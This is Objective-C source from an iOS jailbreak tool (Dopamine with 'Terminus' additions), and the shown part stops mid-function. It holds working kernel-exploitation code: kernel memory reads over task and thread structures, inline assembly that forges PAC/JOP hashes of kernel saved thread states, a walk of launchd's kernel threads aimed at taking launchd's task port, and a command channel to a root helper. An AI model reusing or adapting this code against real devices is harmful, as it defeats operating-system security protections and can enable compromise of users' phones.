//
//  Jailbreaker.m
//  Dopamine
//
//  Created by Lars Fröder on 10.01.24.
//

#import "DOJailbreaker.h"
#import "DOEnvironmentManager.h"
#import "DOExploitManager.h"
#import "DOUIManager.h"
#import "DOPreferenceManager.h"
#import <sys/stat.h>
#import <compression.h>
#import <xpf/xpf.h>
#import <dlfcn.h>
#import <libjailbreak/codesign.h>
#import <libjailbreak/primitives.h>
#import <libjailbreak/primitives_IOSurface.h>
#import <libjailbreak/physrw_pte.h>
#import <libjailbreak/physrw.h>
#import <libjailbreak/translation.h>
#import <libjailbreak/kernel.h>
#import <libjailbreak/info.h>
#import <libjailbreak/util.h>
#import <libjailbreak/trustcache.h>
#import <libjailbreak/trustcache_fs.h>
#import <libjailbreak/jbserver_boomerang.h>
#import <libjailbreak/terminus_bridge.h>
#import <mach/mach.h>
#import <mach/task.h>
#import <mach/mach_traps.h>
#import <mach/task_info.h>
#import <mach/thread_act.h>
#import <mach-o/dyld.h>
#import <libjailbreak/signatures.h>
#import <libjailbreak/jbclient_xpc.h>
#import <libjailbreak/jbclient_mach.h>
#import <libjailbreak/kcall_arm64.h>
#import <libjailbreak/basebin_gen.h>
#import <CoreServices/LSApplicationProxy.h>
#import <sys/utsname.h>
#import "spawn.h"
#import "clock_alarm.h"
#import <IOSurface/IOSurfaceRef.h>
#import <mach/mach_port.h>
#import "../../../BaseBin/libjailbreak/vendor/terminus/krw.h"
int posix_spawnattr_set_registered_ports_np(posix_spawnattr_t * __restrict attr, mach_port_t portarray[], uint32_t count);

#define kCFPreferencesNoContainer CFSTR("kCFPreferencesNoContainer")
void _CFPreferencesSetValueWithContainer(CFStringRef key, CFPropertyListRef value, CFStringRef applicationID, CFStringRef userName, CFStringRef hostName, CFStringRef containerPath);
Boolean _CFPreferencesSynchronizeWithContainer(CFStringRef applicationID, CFStringRef userName, CFStringRef hostName, CFStringRef containerPath);
CFArrayRef _CFPreferencesCopyKeyListWithContainer(CFStringRef applicationID, CFStringRef userName, CFStringRef hostName, CFStringRef containerPath);
CFDictionaryRef _CFPreferencesCopyMultipleWithContainer(CFArrayRef keysToFetch, CFStringRef applicationID, CFStringRef userName, CFStringRef hostName, CFStringRef containerPath);

//char *_dirhelper(int a, char *dst, size_t size);

NSString *const JBErrorDomain = @"JBErrorDomain";
typedef NS_ENUM(NSInteger, JBErrorCode) {
    JBErrorCodeFailedToFindKernel            = -1,
    JBErrorCodeFailedKernelPatchfinding      = -2,
    JBErrorCodeFailedLoadingExploit          = -3,
    JBErrorCodeFailedExploitation            = -4,
    JBErrorCodeFailedBuildingPhysRW          = -5,
    JBErrorCodeFailedCleanup                 = -6,
    JBErrorCodeFailedGetRoot                 = -7,
    JBErrorCodeFailedUnsandbox               = -8,
    JBErrorCodeFailedPlatformize             = -9,
    JBErrorCodeFailedBasebinTrustcache       = -10,
    JBErrorCodeFailedLaunchdInjection        = -11,
    JBErrorCodeFailedInitProtection          = -12,
    JBErrorCodeFailedInitFakeLib             = -13,
    JBErrorCodeFailedDuplicateApps           = -14,
};

@interface DOJailbreaker ()
@property(nonatomic) BOOL appBulkSessionActive;
@property(nonatomic) BOOL appPausedLaunchdBulk;
- (int)acquireAppBulkSession;
- (void)releaseAppBulkSessionAndResumeLaunchd;
- (NSError *)elevatePrivilegesWritableOnly;
- (NSString *)acquireTerminusLaunchdTaskPort;
- (void)runWithErrorInternal:(NSError **)errOut didRemoveJailbreak:(BOOL*)didRemove showLogs:(BOOL *)showLogs;
@end

static BOOL gTerminusBulkSessionVerified = NO;

static void TerminusProgress(NSString *line)
{
    if (line.length) terminus_progress_mark(line.UTF8String);
}

// Runs one command in the root helper (terminushelper) through the command and
// result files in Documents. Returns the helper STATUS, or -1 on timeout.
int DOTerminusAgentCommand(NSArray<NSString *> *arguments, NSDictionary **resultOut)
{
    if (arguments.count == 0) return -1;
    NSString *docs = [NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES) firstObject];
    NSString *cmdPath = [docs stringByAppendingPathComponent:@"terminus-agent.cmd"];
    NSString *tmpPath = [cmdPath stringByAppendingPathExtension:@"tmp"];
    NSString *resultPath = [docs stringByAppendingPathComponent:@"terminus-agent.result"];
    NSFileManager *fileManager = [NSFileManager defaultManager];

    NSMutableString *line = [NSMutableString string];
    for (NSString *argument in arguments) {
        if (line.length) [line appendString:@" "];
        NSString *escaped = [argument stringByReplacingOccurrencesOfString:@"\"" withString:@""];
        if (escaped.length == 0 || [escaped rangeOfCharacterFromSet:[NSCharacterSet whitespaceCharacterSet]].location != NSNotFound) {
            [line appendFormat:@"\"%@\"", escaped];
        } else {
            [line appendString:escaped];
        }
    }
    [line appendString:@"\n"];

    [fileManager removeItemAtPath:resultPath error:nil];
    if (![[line dataUsingEncoding:NSUTF8StringEncoding] writeToFile:tmpPath atomically:YES] ||
        rename(tmpPath.fileSystemRepresentation, cmdPath.fileSystemRepresentation) != 0) {
        TerminusProgress([NSString stringWithFormat:@"APP agent write cmd failed errno=%d", errno]);
        return -1;
    }

    NSDictionary *result = nil;
    for (int attempt = 0; attempt < 3600; attempt++) {
        if ([fileManager fileExistsAtPath:resultPath]) {
            NSString *text = [NSString stringWithContentsOfFile:resultPath encoding:NSUTF8StringEncoding error:nil];
            if (text.length) {
                NSMutableDictionary *parsed = [NSMutableDictionary dictionary];
                for (NSString *resultLine in [text componentsSeparatedByString:@"\n"]) {
                    NSRange equals = [resultLine rangeOfString:@"="];
                    if (equals.location == NSNotFound || equals.location == 0) continue;
                    parsed[[resultLine substringToIndex:equals.location]] = [resultLine substringFromIndex:equals.location + 1];
                }
                result = parsed;
                break;
            }
        }
        usleep(50 * 1000);
    }
    if (resultOut) *resultOut = result;
    if (!result) {
        TerminusProgress([NSString stringWithFormat:@"APP agent timeout cmd=%@", arguments.firstObject ?: @"?"]);
        return -1;
    }
    int status = [result[@"STATUS"] intValue];
    TerminusProgress([NSString stringWithFormat:@"APP agent %@ status=%d detail=%@",
        arguments.firstObject ?: @"?", status, result[@"DETAIL"] ?: @""]);
    return status;
}

static BOOL TerminusCheckedRead(uint64_t address, void *output, size_t size)
{
    if (!address || !output || size == 0) return NO;
    return kreadbuf(address, output, size) == 0;
}

static uint64_t TerminusReadPtr(uint64_t address)
{
    uint64_t raw = 0;
    if (!TerminusCheckedRead(address, &raw, sizeof(raw))) return 0;
    return UNSIGN_PTR(raw);
}

static mach_port_t gTerminusLaunchdTaskPort = MACH_PORT_NULL;

typedef struct __attribute__((packed)) {
    mach_msg_header_t head;
    mach_msg_body_t body;
    mach_msg_port_descriptor_t port;
    uint64_t cookie;
} TerminusPortBridgeMessage;

typedef struct {
    mach_port_t port;
    int stage;
    kern_return_t kr;
    uint64_t selfField;
    uint64_t selfRaw;
    uint32_t selfBits;
    uint32_t slotOffset;
    int rawHits;
    uint64_t targetRaw;
    uint64_t targetPtr;
    uint32_t targetWord;
    uint64_t targetKobject;
    int targetOK;
    int writeStatus;
    uint64_t donorField;
    uint64_t donorRaw;
    uint32_t donorBits;
    int restoreStatus;
    kern_return_t sendKR;
    kern_return_t recvKR;
    mach_port_t acquired;
    kern_return_t pidKR;
    pid_t pid;
    kern_return_t basicKR;
    kern_return_t lookupKR;
    uint32_t lookupCount;
    uint32_t slot2;
} TerminusPortBridgeInfo;

static BOOL TerminusKernelPointer(uint64_t value)
{
    uint64_t mask = kconstant(pointer_mask);
    return value != 0 && (value & mask) == mask && (value & 7) == 0;
}

#pragma mark - Terminus read-only escalation diagnostics

// Same layout as ARM_THREAD_STATE64 (exported by thread_get_state).
typedef struct {
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t flags;
} TerminusThreadState;

// Kernel ARM_SAVED_STATE64, as kept in thread->machine.upcb.
typedef struct {
    uint32_t flavor;
    uint32_t reserved;
    uint64_t x[29];
    uint64_t fp;
    uint64_t lr;
    uint64_t sp;
    uint64_t pc;
    uint32_t cpsr;
    uint32_t trailing;
    uint64_t far;
    uint64_t esr;
    uint64_t jophash;
} TerminusSavedState64;

_Static_assert(offsetof(TerminusSavedState64, fp) == 0xf0 &&
               offsetof(TerminusSavedState64, lr) == 0xf8 &&
               offsetof(TerminusSavedState64, sp) == 0x100 &&
               offsetof(TerminusSavedState64, pc) == 0x108 &&
               offsetof(TerminusSavedState64, cpsr) == 0x110 &&
               offsetof(TerminusSavedState64, jophash) == 0x128 &&
               sizeof(TerminusSavedState64) == 0x130,
               "unexpected saved state layout");

typedef struct {
    mach_port_t port;
    mach_port_t threadPort;
    int phase;
    kern_return_t kr;
    uint8_t buffer[0x100] __attribute__((aligned(16)));
} TerminusDiagThreadCtx;

static BOOL TerminusHeapPointer(uint64_t value)
{
    return (value & 0xfffffff000000000ULL) == 0xffffffe000000000ULL && (value & 7) == 0;
}

static uint64_t TerminusLocalAUTDA(uint64_t value, uint64_t modifier)
{
    uint64_t result = value;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0xdac11a30\n" // autda x16, x17
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

// Field offsets of struct machine_thread on 24B5110a, from machine_thread_create.
// 0: arm_machine_flags, 1: contextData, 2: upcb (signed), 3: kstackptr (signed),
// 4: CpuDatap, 5: rop_pid, 6: jop_pid, 7: umatrix_hdr (signed).
static void TerminusThreadFields(const uint8_t *bytes, uint64_t *fields)
{
    memcpy(&fields[0], bytes + 0x100, 8);
    memcpy(&fields[1], bytes + 0x108, 8);
    memcpy(&fields[2], bytes + 0x110, 8);
    memcpy(&fields[3], bytes + 0x150, 8);
    memcpy(&fields[4], bytes + 0x1b8, 8);
    memcpy(&fields[5], bytes + 0x1c8, 8);
    memcpy(&fields[6], bytes + 0x1d0, 8);
    memcpy(&fields[7], bytes + 0x128, 8);
}

static uint64_t TerminusUpcbCanonical(uint64_t threadAddr, uint64_t rawUpcb)
{
    uint64_t modifier = (0x1e91ULL << 48) | ((threadAddr + 0x110) & 0xffffffffffffULL);
    return TerminusLocalAUTDA(rawUpcb, modifier);
}

static uint64_t TerminusLocalPACGA(uint64_t value, uint64_t modifier)
{
    uint64_t result = value;
    __asm__ volatile(
        "mov x16, %[value]\n"
        "mov x17, %[modifier]\n"
        ".long 0x9ad13210\n"
        "mov %[value], x16\n"
        : [value] "+r"(result)
        : [modifier] "r"(modifier)
        : "x16", "x17");
    return result;
}

static uint64_t TerminusComputeJOPHash(uint64_t savedState, uint64_t pc, uint64_t cpsrIn, uint64_t lr, uint64_t x16, uint64_t x17)
{
    uint64_t cpsr = cpsrIn;
    if ((cpsr & 0xc) == 0) cpsr &= ~0x20000000ULL;
    uint64_t chain = TerminusLocalPACGA((savedState << 4) | 2, pc);
    uint64_t binding = pc << 2;
    binding = (binding & ~3ULL) | ((cpsr >> 2) & 3);
    binding = (binding << 3) | 2;
    chain = (chain & 0xffffffff00000000ULL) | (binding & 0xffffffffULL);
    chain = TerminusLocalPACGA(chain, cpsr);
    chain = (chain & 0xffffffff00000000ULL) | (binding & 0xffffffffULL);
    chain = TerminusLocalPACGA(chain, lr);
    chain = (chain & 0xffffffff00000000ULL) | (binding & 0xffffffffULL);
    chain = TerminusLocalPACGA(chain, x16);
    chain = (chain & 0xffffffff00000000ULL) | (binding & 0xffffffffULL);
    return TerminusLocalPACGA(chain, x17);
}

static BOOL TerminusSharedCacheSlide(uint64_t *slideOut)
{
    void *sym = dlsym(RTLD_DEFAULT, "dlopen");
    Dl_info info;
    memset(&info, 0, sizeof(info));
    if (!sym || dladdr(sym, &info) == 0 || !info.dli_fbase) return NO;
    uint32_t count = _dyld_image_count();
    for (uint32_t i = 0; i < count; i++) {
        if ((const void *)_dyld_get_image_header(i) == info.dli_fbase) {
            if (slideOut) *slideOut = (uint64_t)(intptr_t)_dyld_get_image_vmaddr_slide(i);
            return YES;
        }
    }
    return NO;
}

static void *TerminusDiagHelperMain(void *arg)
{
    TerminusDiagThreadCtx *ctx = (TerminusDiagThreadCtx *)arg;
    ctx->threadPort = mach_thread_self();
    __atomic_store_n(&ctx->phase, 2, __ATOMIC_SEQ_CST);
    memset(ctx->buffer, 0, sizeof(ctx->buffer));
    ctx->kr = mach_msg((mach_msg_header_t *)ctx->buffer, MACH_RCV_MSG | MACH_RCV_TIMEOUT, 0,
                       (mach_msg_size_t)sizeof(ctx->buffer), ctx->port, 20000, MACH_PORT_NULL);
    __atomic_store_n(&ctx->phase, 3, __ATOMIC_SEQ_CST);
    return NULL;
}

// Read-only diagnostics, version 2. It reads only objects that are known to
// exist (task, thread, and the arm_context object taken from contextData). It
// never reads a pointer just because it looks like a kernel heap pointer.
static void TerminusRunReadOnlyDiagnosticsV2(uint64_t selfTask, uint64_t launchdTask)
{
    TerminusProgress(@"APP diag2 begin");
    if (!selfTask || !launchdTask) {
        TerminusProgress([NSString stringWithFormat:@"APP diag2 invalid_tasks self=0x%llx launchd=0x%llx", selfTask, launchdTask]);
        return;
    }

    // 1. Thread list head and main thread fields.
    uint64_t head = selfTask + koffsetof(task, threads);
    uint64_t firstThread = TerminusReadPtr(head);
    mach_port_t mainPort = pthread_mach_thread_np(pthread_self());
    uint64_t mainKThread = task_get_ipc_port_kobject(selfTask, mainPort);
    uint8_t *mainBytes = calloc(1, 0x700);
    uint8_t *threadBytes = calloc(1, 0x700);
    BOOL mainReadOK = (mainKThread && kreadbuf(mainKThread, mainBytes, 0x700) == 0);
    uint64_t mf[8] = {0};
    uint64_t mUpcb = 0;
    if (mainReadOK) {
        TerminusThreadFields(mainBytes, mf);
        mUpcb = TerminusUpcbCanonical(mainKThread, mf[2]);
    }
    TerminusProgress([NSString stringWithFormat:@"APP diag2 list head=0x%llx first=0x%llx main=0x%llx read=%d flags=0x%llx ctx=0x%llx upcbraw=0x%llx upcb=0x%llx kstackraw=0x%llx cpu=0x%llx rop=0x%llx jop=0x%llx q128=0x%llx",
        head, firstThread, mainKThread, mainReadOK, mf[0], mf[1], mf[2], mUpcb, mf[3], mf[4], mf[5], mf[6], mf[7]]);
    TerminusProgress([NSString stringWithFormat:@"APP diag2 koff ctx=0x%x kstack=0x%x cpu=0x%x recover=0x%x",
        koffsetof(thread, machine_contextData), koffsetof(thread, machine_kstackptr), koffsetof(thread, machine_CpuDatap), koffsetof(thread, recover)]);

    // 2. Helper thread blocked in mach_msg on a private port.
    mach_port_t rcvPort = MACH_PORT_NULL;
    kern_return_t allocKR = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &rcvPort);
    if (allocKR == KERN_SUCCESS) {
        mach_port_insert_right(mach_task_self(), rcvPort, rcvPort, MACH_MSG_TYPE_MAKE_SEND);
    }
    TerminusDiagThreadCtx *ctx = calloc(1, sizeof(*ctx));
    ctx->port = rcvPort;
    ctx->threadPort = MACH_PORT_NULL;
    pthread_t helperThread;
    int createRC = pthread_create(&helperThread, NULL, TerminusDiagHelperMain, ctx);
    for (int i = 0; i < 1000 && __atomic_load_n(&ctx->phase, __ATOMIC_SEQ_CST) < 2; i++) usleep(1000);
    BOOL helperReady = (createRC == 0 && __atomic_load_n(&ctx->phase, __ATOMIC_SEQ_CST) >= 2);
    usleep(200000);
    mach_port_t helperPort = ctx->threadPort;
    uint64_t helperKThread = helperPort ? task_get_ipc_port_kobject(selfTask, helperPort) : 0;
    TerminusThreadState ts;
    memset(&ts, 0, sizeof(ts));
    mach_msg_type_number_t tsCount = ARM_THREAD_STATE64_COUNT;
    kern_return_t stateKR = helperPort ? thread_get_state(helperPort, ARM_THREAD_STATE64, (thread_state_t)&ts, &tsCount) : KERN_INVALID_ARGUMENT;
    TerminusProgress([NSString stringWithFormat:@"APP diag2 helper ready=%d port=0x%x kthread=0x%llx state_kr=0x%x count=%u x0=0x%llx x4=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx cpsr=0x%x buf=0x%llx",
        helperReady, helperPort, helperKThread, stateKR, tsCount, ts.x[0], ts.x[4], ts.pc, ts.lr, ts.sp, ts.cpsr, (uint64_t)(uintptr_t)ctx->buffer]);

    // 3. Helper thread fields, canonical upcb, and JOP hash checks.
    BOOL helperReadOK = (helperKThread && kreadbuf(helperKThread, threadBytes, 0x700) == 0);
    uint64_t hf[8] = {0};
    uint64_t hUpcb = 0;
    if (helperReadOK) {
        TerminusThreadFields(threadBytes, hf);
        hUpcb = TerminusUpcbCanonical(helperKThread, hf[2]);
    }
    TerminusProgress([NSString stringWithFormat:@"APP diag2 helper_fields read=%d flags=0x%llx ctx=0x%llx upcbraw=0x%llx upcb=0x%llx same=%d kstackraw=0x%llx cpu=0x%llx rop=0x%llx jop=0x%llx q128=0x%llx",
        helperReadOK, hf[0], hf[1], hf[2], hUpcb, (hUpcb == hf[1]), hf[3], hf[4], hf[5], hf[6], hf[7]]);

    TerminusSavedState64 hss;
    memset(&hss, 0, sizeof(hss));
    BOOL hStateOK = (hf[1] && TerminusHeapPointer(hf[1]) && TerminusCheckedRead(hf[1], &hss, sizeof(hss)) && (hss.flavor & 0xffff) == 0x15);
    uint64_t stored = hStateOK ? hss.jophash : 0;
    uint64_t calcCtx = 0, calcUpcb = 0, calcPcM4 = 0, calcPcP4 = 0, calcSwap = 0, calcCarry = 0;
    if (hStateOK) {
        calcCtx = TerminusComputeJOPHash(hf[1], hss.pc, hss.cpsr, hss.lr, hss.x[16], hss.x[17]);
        calcUpcb = TerminusComputeJOPHash(hUpcb, hss.pc, hss.cpsr, hss.lr, hss.x[16], hss.x[17]);
        calcPcM4 = TerminusComputeJOPHash(hf[1], hss.pc - 4, hss.cpsr, hss.lr, hss.x[16], hss.x[17]);
        calcPcP4 = TerminusComputeJOPHash(hf[1], hss.pc + 4, hss.cpsr, hss.lr, hss.x[16], hss.x[17]);
        calcSwap = TerminusComputeJOPHash(hf[1], hss.pc, hss.cpsr, hss.lr, hss.x[17], hss.x[16]);
        calcCarry = TerminusComputeJOPHash(hf[1], hss.pc, hss.cpsr | 0x20000000U, hss.lr, hss.x[16], hss.x[17]);
    }
    TerminusProgress([NSString stringWithFormat:@"APP diag2 state ok=%d fl=0x%x pc=0x%llx lr=0x%llx sp=0x%llx x0=0x%llx x16=0x%llx x17=0x%llx cpsr=0x%x stored=0x%llx",
        hStateOK, hss.flavor, hss.pc, hss.lr, hss.sp, hss.x[0], hss.x[16], hss.x[17], hss.cpsr, stored]);
    TerminusProgress([NSString stringWithFormat:@"APP diag2 hash calc=0x%llx upcb=0x%llx m4=0x%llx p4=0x%llx swap=0x%llx carry=0x%llx match_ctx=%d match_upcb=%d match_m4=%d match_p4=%d match_swap=%d match_carry=%d",
        calcCtx, calcUpcb, calcPcM4, calcPcP4, calcSwap, calcCarry, (stored && calcCtx == stored), (stored && calcUpcb == stored), (stored && calcPcM4 == stored), (stored && calcPcP4 == stored), (stored && calcSwap == stored), (stored && calcCarry == stored)]);

    // 4. Find the thread.task_threads link offset from the list links.
    uint32_t tttOff = 0;
    int tttHeadHits = 0, tttHelperHits = 0;
    if (helperReadOK) {
        for (uint32_t off = 0; off + 8 <= 0x700; off += 8) {
            uint64_t v = 0;
            memcpy(&v, threadBytes + off, 8);
            if (v == head) { tttHeadHits++; if (!tttOff) tttOff = off; }
        }
    }
    if (mainReadOK) {
        for (uint32_t off = 0; off + 8 <= 0x700; off += 8) {
            uint64_t v = 0;
            memcpy(&v, mainBytes + off, 8);
            if (helperKThread && v == helperKThread) { tttHelperHits++; if (!tttOff) tttOff = off; }
        }
    }
    TerminusProgress([NSString stringWithFormat:@"APP diag2 ttt off=0x%x head_hits=%d main_helper_hits=%d", tttOff, tttHeadHits, tttHelperHits]);

    // 5. Shared region slide offset in struct task.
    uint64_t selfSlide = 0;
    BOOL haveSlide = TerminusSharedCacheSlide(&selfSlide);
    uint8_t *selfTaskBytes = calloc(1, 0x800);
    uint8_t *launchdTaskBytes = calloc(1, 0x800);
    BOOL selfTaskRead = (kreadbuf(selfTask, selfTaskBytes, 0x800) == 0);
    BOOL launchdTaskRead = (kreadbuf(launchdTask, launchdTaskBytes, 0x800) == 0);
    uint32_t slideOff = 0;
    int slideHits = 0;
    if (haveSlide && selfSlide && selfTaskRead) {
        for (uint32_t off = 0; off + 8 <= 0x800; off += 8) {
            uint64_t v = 0;
            memcpy(&v, selfTaskBytes + off, 8);
            if (v == selfSlide) { slideHits++; if (!slideOff) slideOff = off; }
        }
    }
    uint64_t launchdSlide = 0;
    if (slideOff && launchdTaskRead) memcpy(&launchdSlide, launchdTaskBytes + slideOff, 8);
    TerminusProgress([NSString stringWithFormat:@"APP diag2 slide self=0x%llx have=%d off=0x%x hits=%d launchd=0x%llx",
        selfSlide, haveSlide, slideOff, slideHits, launchdSlide]);

    // 6. launchd thread walk, using the link offset found in step 4.
    uint64_t lHead = launchdTask + koffsetof(task, threads);
    uint64_t lCur = TerminusReadPtr(lHead);
    int lCount = 0, lStates = 0;
    if (!tttOff) {
        TerminusProgress([NSString stringWithFormat:@"APP diag2 launchd skip ttt_off=0 head_next=0x%llx", lCur]);
    } else {
        while (lCount < 16 && lCur && lCur != lHead && TerminusKernelPointer(lCur)) {
            lCount++;
            uint64_t lf[8] = {0};
            BOOL readOK = (kreadbuf(lCur, threadBytes, 0x700) == 0);
            uint64_t lUpcb = 0;
            if (readOK) {
                TerminusThreadFields(threadBytes, lf);
                lUpcb = TerminusUpcbCanonical(lCur, lf[2]);
            }
            TerminusSavedState64 lss;
            memset(&lss, 0, sizeof(lss));
            BOOL stateOK = (readOK && TerminusHeapPointer(lf[1]) && TerminusCheckedRead(lf[1], &lss, sizeof(lss)) && (lss.flavor & 0xffff) == 0x15);
            if (stateOK) {
                lStates++;
                uint64_t localPC = (launchdSlide && selfSlide) ? (lss.pc - launchdSlide + selfSlide) : 0;
                TerminusProgress([NSString stringWithFormat:@"APP diag2 lthread n=%d t=0x%llx ctx=0x%llx upcb=0x%llx same=%d rop=0x%llx jop=0x%llx pc=0x%llx lpc=0x%llx lr=0x%llx sp=0x%llx x0=0x%llx x4=0x%llx x16=0x%llx x17=0x%llx cpsr=0x%x hash=0x%llx",
                    lCount, lCur, lf[1], lUpcb, (lUpcb == lf[1]), lf[5], lf[6], lss.pc, localPC, lss.lr, lss.sp, lss.x[0], lss.x[4], lss.x[16], lss.x[17], lss.cpsr, lss.jophash]);
            } else {
                TerminusProgress([NSString stringWithFormat:@"APP diag2 lthread n=%d t=0x%llx read=%d ctx=0x%llx upcb=0x%llx rop=0x%llx jop=0x%llx no_state=1",
                    lCount, lCur, readOK, lf[1], lUpcb, lf[5], lf[6]]);
            }
            if (!readOK) break;
            uint64_t next = 0;
            memcpy(&next, threadBytes + tttOff, 8);
            next = UNSIGN_PTR(next);
            if (next == lCur) break;
            lCur = next;
        }
        TerminusProgress([NSString stringWithFormat:@"APP diag2 launchd count=%d states=%d stop=0x%llx", lCount, lStates, lCur]);
    }

    // 7. Wake helper and clean up.
    mach_msg_header_t wake;
    memset(&wake, 0, sizeof(wake));
    wake.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    wake.msgh_size = (mach_msg_size_t)sizeof(wake);
    wake.msgh_remote_port = rcvPort;
    wake.msgh_id = 0x44494147;
    mach_msg(&wake, MACH_SEND_MSG, (mach_msg_size_t)sizeof(wake), 0, MACH_PORT_NULL, MACH_MSG_TIMEOUT_NONE, MACH_PORT_NULL);
    if (createRC == 0) pthread_join(helperThread, NULL);
    if (helperPort) mach_port_deallocate(mach_task_self(), helperPort);
    if (rcvPort) mach_port_destroy(mach_task_self(), rcvPort);
    free(mainBytes);
    free(threadBytes);
    free(selfTaskBytes);
    free(launchdTaskBytes);
    free(ctx);
    TerminusProgress(@"APP diag2 end");
}

// Read-only only: no kernel write is issued here. It discovers the thread
// layout of this kernel (task_threads link offset, machine.upcb offset), checks
// that the local PACGA JOP hash chain reproduces the stored hash of our own
// blocked helper thread, and reads the launchd thread saved states.
static void TerminusRunReadOnlyDiagnostics(uint64_t selfTask, uint64_t launchdTask)
{
    TerminusProgress(@"APP diag begin");
    if (!selfTask || !launchdTask) {
        TerminusProgress([NSString stringWithFormat:@"APP diag invalid_tasks self=0x%llx launchd=0x%llx", selfTask, launchdTask]);
        return;
    }

    // 1. Self task thread list.
    uint64_t head = selfTask + koffsetof(task, threads);
    uint64_t entries[64];
    int entryCount = 0;
    BOOL listOK = YES;
    uint64_t cur = TerminusReadPtr(head);
    for (int i = 0; i < 64 && cur && cur != head; i++) {
        if (!TerminusKernelPointer(cur)) { listOK = NO; break; }
        entries[entryCount++] = cur;
        uint64_t nextRaw = 0;
        if (!TerminusCheckedRead(cur, &nextRaw, sizeof(nextRaw))) { listOK = NO; break; }
        cur = UNSIGN_PTR(nextRaw);
    }
    TerminusProgress([NSString stringWithFormat:@"APP diag list head=0x%llx count=%d ok=%d first=0x%llx", head, entryCount, listOK, entryCount ? entries[0] : 0]);

    // 2. Own main thread kobject + thread_task_threads link offset.
    mach_port_t mainPort = pthread_mach_thread_np(pthread_self());
    uint64_t mainKThread = task_get_ipc_port_kobject(selfTask, mainPort);
    uint32_t tttOff = 0;
    int tttHits = 0;
    for (int i = 0; i < entryCount; i++) {
        uint64_t e = entries[i];
        if (mainKThread && e > mainKThread && e - mainKThread < 0x800 && ((e - mainKThread) & 7) == 0) {
            tttHits++;
            if (!tttOff) tttOff = (uint32_t)(e - mainKThread);
        }
    }
    TerminusProgress([NSString stringWithFormat:@"APP diag main kthread=0x%llx ttt_off=0x%x ttt_hits=%d", mainKThread, tttOff, tttHits]);

    // 3. Helper thread blocked in mach_msg on a private port.
    mach_port_t rcvPort = MACH_PORT_NULL;
    kern_return_t allocKR = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &rcvPort);
    if (allocKR == KERN_SUCCESS) {
        mach_port_insert_right(mach_task_self(), rcvPort, rcvPort, MACH_MSG_TYPE_MAKE_SEND);
    }
    TerminusDiagThreadCtx *ctx = calloc(1, sizeof(*ctx));
    ctx->port = rcvPort;
    ctx->threadPort = MACH_PORT_NULL;
    pthread_t helperThread;
    int createRC = pthread_create(&helperThread, NULL, TerminusDiagHelperMain, ctx);
    for (int i = 0; i < 1000 && __atomic_load_n(&ctx->phase, __ATOMIC_SEQ_CST) < 2; i++) usleep(1000);
    BOOL helperReady = (createRC == 0 && __atomic_load_n(&ctx->phase, __ATOMIC_SEQ_CST) >= 2);
    usleep(200000);
    mach_port_t helperPort = ctx->threadPort;
    uint64_t helperKThread = helperPort ? task_get_ipc_port_kobject(selfTask, helperPort) : 0;
    uint64_t helperEntry = (tttOff && helperKThread) ? helperKThread + tttOff : 0;
    BOOL helperInList = NO;
    for (int i = 0; i < entryCount; i++) {
        if (entries[i] == helperEntry) helperInList = YES;
    }
    TerminusProgress([NSString stringWithFormat:@"APP diag helper ready=%d port=0x%x kthread=0x%llx entry=0x%llx in_list=%d", helperReady, helperPort, helperKThread, helperEntry, helperInList]);

    TerminusThreadState ts;
    memset(&ts, 0, sizeof(ts));
    mach_msg_type_number_t tsCount = ARM_THREAD_STATE64_COUNT;
    kern_return_t stateKR = helperPort ? thread_get_state(helperPort, ARM_THREAD_STATE64, (thread_state_t)&ts, &tsCount) : KERN_INVALID_ARGUMENT;
    TerminusProgress([NSString stringWithFormat:@"APP diag helper state kr=0x%x count=%u x0=0x%llx x1=0x%llx x4=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx cpsr=0x%x buf=0x%llx",
        stateKR, tsCount, ts.x[0], ts.x[1], ts.x[4], ts.pc, ts.lr, ts.sp, ts.cpsr, (uint64_t)(uintptr_t)ctx->buffer]);

    // 4. Scan helper kernel thread for the saved-state (upcb) pointer.
    uint8_t *threadBytes = calloc(1, 0x600);
    uint32_t upcbOff = 0;
    uint64_t savedAddr = 0;
    int flavorHits = 0, matchHits = 0;
    BOOL threadReadOK = NO;
    if (helperKThread && kreadbuf(helperKThread, threadBytes, 0x600) == 0) {
        threadReadOK = YES;
        for (uint32_t off = 0; off + 8 <= 0x600; off += 8) {
            uint64_t raw = 0;
            memcpy(&raw, threadBytes + off, 8);
            uint64_t ptr = UNSIGN_PTR(raw);
            if (!TerminusHeapPointer(ptr)) continue;
            uint32_t flavor = 0;
            if (!TerminusCheckedRead(ptr, &flavor, sizeof(flavor)) || (flavor & 0xffff) != 0x15) continue;
            flavorHits++;
            TerminusSavedState64 cand;
            memset(&cand, 0, sizeof(cand));
            if (!TerminusCheckedRead(ptr, &cand, sizeof(cand))) continue;
            if (cand.x[0] == (uint64_t)(uintptr_t)ctx->buffer && cand.x[0] == ts.x[0]) {
                matchHits++;
                if (!upcbOff) {
                    upcbOff = off;
                    savedAddr = ptr;
                    uint64_t calc = TerminusComputeJOPHash(ptr, cand.pc, cand.cpsr, cand.lr, cand.x[16], cand.x[17]);
                    TerminusProgress([NSString stringWithFormat:@"APP diag saved fl=0x%x off=0x%x addr=0x%llx pc=0x%llx lr=0x%llx sp=0x%llx x0=0x%llx x16=0x%llx x17=0x%llx cpsr=0x%x hash=0x%llx calc=0x%llx match=%d",
                        cand.flavor, off, ptr, cand.pc, cand.lr, cand.sp, cand.x[0], cand.x[16], cand.x[17], cand.cpsr, cand.jophash, calc, cand.jophash == calc]);
                }
            }
        }
    }
    uint64_t q100 = 0, q110 = 0, q150 = 0, q1b8 = 0, q1d0 = 0, q1d8 = 0;
    memcpy(&q100, threadBytes + 0x100, 8);
    memcpy(&q110, threadBytes + 0x110, 8);
    memcpy(&q150, threadBytes + 0x150, 8);
    memcpy(&q1b8, threadBytes + 0x1b8, 8);
    memcpy(&q1d0, threadBytes + 0x1d0, 8);
